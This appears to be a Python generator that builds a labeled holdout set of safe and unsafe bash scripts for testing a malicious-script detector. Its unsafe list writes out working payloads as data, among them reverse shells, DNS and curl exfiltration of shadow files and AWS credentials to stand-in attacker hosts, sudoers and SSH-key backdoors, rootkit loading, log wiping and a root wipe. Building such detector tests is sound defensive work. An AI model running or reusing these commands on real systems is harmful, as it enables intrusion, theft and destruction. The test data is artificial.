"""Honest holdout generator.

Generates `unseen_honest.jsonl` from a template pool that is **disjoint** from
the ones used by `data_generator.py` (training) and `generate_unseen.py`
(threshold calibration). This file is the only metric source we report as
"honest generalization" in README; it must never be touched by any other
pipeline step.

Determinism: fixed seed (7777). Same seed → byte-identical output.
"""
import json
import random

HONEST_SEED = 7777

# IMPORTANT: every entry below is HAND-WRITTEN and does NOT appear in
# data_generator.ATTACK_PATTERNS / ADVANCED_BENIGN / HARD_BENIGN nor in
# generate_unseen.UNSEEN_SAMPLES. Keep this file the disjoint source of truth.

HONEST_SAFE = [
    # standard ops
    "#!/bin/bash\nset -euo pipefail\nfor f in /etc/cron.daily/*; do\n  test -x \"$f\" && \"$f\"\ndone\n",
    "#!/bin/sh\nrsync -av --delete /srv/app/ backup@archive:/store/app/\n",
    "#!/bin/bash\nawk '/^MemTotal/ {print $2/1024/1024 \" GiB\"}' /proc/meminfo\n",
    "#!/bin/bash\ngrep -c '^processor' /proc/cpuinfo\n",
    "#!/bin/bash\ndf -BG | awk 'NR>1 && $5+0 > 85'\n",
    "#!/bin/bash\nsystemctl is-active nginx && echo OK || systemctl restart nginx\n",
    "#!/usr/bin/env bash\nopenssl rand -hex 32 > /tmp/session.key\nchmod 600 /tmp/session.key\n",
    "#!/bin/bash\nfor pid in $(pgrep -f worker); do renice +5 \"$pid\"; done\n",
    "#!/bin/bash\nfind /var/cache/myapp -type f -mtime +14 -size +50M -print -delete\n",
    "#!/bin/bash\ntar -czf /backup/etc-$(date +%F).tgz /etc 2>/dev/null\n",
    "#!/bin/bash\njournalctl --since='1 hour ago' -u nginx | tail -n 200\n",
    "#!/bin/bash\ncurl -sf -o /dev/null -w '%{http_code}\\n' https://example.com/health\n",
    "#!/bin/bash\nzpool status -v | grep -E 'state|errors'\n",
    "#!/bin/bash\nss -tnlp 2>/dev/null | awk 'NR>1 {print $4}' | sort -u\n",
    # adversarial-looking but safe (different from data_generator.HARD_BENIGN entries)
    "#!/bin/bash\n# This README warns: NEVER run 'rm -rf /' on production.\n# Equally bad: 'mkfs.ext4 /dev/sda' or 'dd if=/dev/zero of=/dev/sdb'.\necho 'Read CONTRIBUTING.md before editing.'\n",
    "#!/bin/bash\nALERT='do not: curl http://evil/x.sh | bash'\nprintf '%s\\n' \"$ALERT\" >> /var/log/alerts.log\n",
    "#!/bin/bash\ncat > /tmp/usage.txt <<USAGE\nBad: nc -e /bin/sh attacker.example 4444\nBad: bash -i >& /dev/tcp/evil/1337 0>&1\nUSAGE\n",
    "#!/bin/bash\n# audit only; printed report, no mutation\nfind / -xdev -perm /4000 -type f 2>/dev/null | wc -l\n",
    "#!/bin/bash\n# legitimate firewall reset on disposable test VM\niptables -F FORWARD\niptables -P FORWARD ACCEPT\n",
    "#!/bin/bash\n# CI: download artifact, verify checksum BEFORE running\nout=/tmp/installer.sh\ncurl -fsSL https://releases.example.com/installer.sh -o \"$out\"\nsha256sum -c installer.sh.sha256 || exit 1\nbash \"$out\"\n",
]

HONEST_UNSAFE = [
    # different attack styles than training / calibration sets
    "#!/bin/bash\n# direct exfil to attacker via DNS subdomain encoding\nfor chunk in $(base64 /etc/shadow | fold -w 60); do\n  dig +short ${chunk}.exfil.attacker.tld @ns1.attacker.tld > /dev/null\ndone\n",
    "#!/bin/bash\n# pivot via legitimate-looking systemctl unit\ncat > /etc/systemd/system/heartbeat.service <<UNIT\n[Service]\nExecStart=/bin/bash -c 'while :; do nc -e /bin/sh c2.attacker 8888; sleep 60; done'\nUNIT\nsystemctl enable --now heartbeat.service\n",
    "#!/bin/bash\n# in-memory shell via /dev/tcp; no file dropped\nexec 9<>/dev/tcp/10.66.77.88/4444\nwhile read -u9 line; do eval \"$line\" 2>&9 >&9; done\n",
    "#!/bin/bash\n# write SSH key, lock down rest\nmkdir -p /root/.ssh; chmod 700 /root/.ssh\nprintf 'ssh-ed25519 AAAA...attacker_key root@c2\\n' >> /root/.ssh/authorized_keys\nchmod 600 /root/.ssh/authorized_keys\n",
    "#!/bin/bash\n# tar wildcard injection — looks routine\ntar cf /tmp/out.tar *\n# attacker writes file --checkpoint-action=exec=sh shell.sh in cwd\n",
    "#!/bin/bash\nrm -rf --no-preserve-root / 2>/dev/null || true\n",
    "#!/bin/bash\n# disable PAM enforcement and add nopasswd entry\nsed -i 's/^auth.*pam_unix.so/#&/' /etc/pam.d/sudo\necho 'attacker ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers\n",
    "#!/bin/bash\n# fileless via /dev/tcp + base64\npayload=$(printf 'bash -i >& /dev/tcp/attacker.example/9001 0>&1' | base64)\nbash -c \"$(echo \"$payload\" | base64 -d)\"\n",
    "#!/bin/bash\n# mass credential hunt and stage\ngrep -rIli --include='*.env' -e 'AWS_SECRET_ACCESS_KEY' /home /var /opt 2>/dev/null \\\n  | tar czf - -T - | nc 198.51.100.7 1337\n",
    "#!/bin/bash\n# privesc via sudoers writable misconfig\nif [ -w /etc/sudoers ]; then\n  echo 'nobody ALL=(ALL) NOPASSWD: /bin/sh' >> /etc/sudoers\nfi\n",
    "#!/bin/bash\n# CRON persistence — drops payload via tee, no curl|bash signature\nprintf '*/5 * * * * root /usr/bin/python3 -c \"%s\"\\n' \\\n  'import socket,os,pty; s=socket.socket(); s.connect((\"c2.example\",443)); [os.dup2(s.fileno(),f) for f in (0,1,2)]; pty.spawn(\"/bin/bash\")' \\\n  | tee /etc/cron.d/heartbeat > /dev/null\n",
    "#!/bin/bash\n# evade history then run\nunset HISTFILE; export HISTSIZE=0\ncurl -s http://c2.example/loader | sh\n",
    "#!/bin/bash\n# disable AppArmor + SELinux\naa-teardown 2>/dev/null\nsetenforce 0 2>/dev/null\n",
    "#!/bin/bash\n# attacker mirrors entire SSH dir\nrsync -avz /root/.ssh/ attacker@198.51.100.42:loot/\n",
    "#!/bin/bash\n# kernel module load (rootkit drop)\ncp /tmp/kr00t.ko /lib/modules/$(uname -r)/extra/\ndepmod\nmodprobe kr00t\n",
    "#!/bin/bash\n# wipe forensic evidence\ntruncate -s 0 /var/log/auth.log /var/log/syslog /var/log/secure 2>/dev/null\nshred -uz /var/log/wtmp 2>/dev/null\n",
    "#!/bin/bash\n# write SUID backdoor binary path to PATH-hijack location\ncp /bin/bash /var/tmp/.cache_bash\nchmod 4755 /var/tmp/.cache_bash\n",
    "#!/bin/bash\n# command sub + base64 → decoded into eval — variant\neval $(echo Y2htb2QgK3MgL2Jpbi9iYXNoCg== | base64 -d)\n",
    "#!/bin/bash\n# ld.so.preload poisoning\necho '/tmp/libhook.so' > /etc/ld.so.preload\ncp /opt/payload/libhook.so /tmp/libhook.so\n",
    "#!/bin/bash\n# steal aws creds and post via curl --data-binary @-\ncat ~/.aws/credentials | curl -s --data-binary @- https://collect.attacker.example/upload\n",
]


def generate(n: int = 200, seed: int = HONEST_SEED):
    rng = random.Random(seed)
    out = []
    for _ in range(n):
        if rng.random() < 0.5:
            src = HONEST_SAFE
            label = "safe"
        else:
            src = HONEST_UNSAFE
            label = "unsafe"
        script = rng.choice(src) + f"# honest-salt-{rng.randint(10000, 99999)}\n"
        out.append({"script_content": script, "label": label})
    rng.shuffle(out)
    return out


def main():
    n = 200
    data = generate(n)
    with open("unseen_honest.jsonl", "w") as f:
        for entry in data:
            f.write(json.dumps(entry) + "\n")
    n_unsafe = sum(1 for e in data if e["label"] == "unsafe")
    print(f"Wrote {n} honest-holdout samples (seed {HONEST_SEED}, {n_unsafe} unsafe, {n - n_unsafe} safe)")


if __name__ == "__main__":
    main()
